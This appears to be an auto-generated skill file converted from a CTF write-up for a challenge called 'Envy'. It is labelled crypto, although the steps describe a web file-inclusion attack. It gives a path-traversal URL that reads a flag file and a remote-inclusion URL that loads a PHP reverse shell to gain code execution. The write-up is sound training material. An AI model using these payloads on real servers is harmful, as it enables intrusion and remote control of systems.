---
id: challenge-envy-94aa95
name: Envy
description: Public ctf 11 write-up for Envy.
category: crypto
triggers: [envy, general, ctf 11]
tools: [python, file]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-816c331a86cf
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Envy

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-816c331a86cf.json` (`TECH-E60F31DF06FDD17D`)
**Source validation:** `imported`

## When to use

- Envy
- general
- CTF 11

## Steps

### 1. Port 8080 LFI

顺便包含一个 webshell 上去就能 rce Documented artifact: http://{target_ip}:8080/index.php?page=../../../../opt/flag.txt

### 2. Port 8080 LFI (command 2)

顺便包含一个 webshell 上去就能 rce Documented artifact: http://{target_ip}:8080/index.php?page=http://{target_ip}/php-reverse-shell.php

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
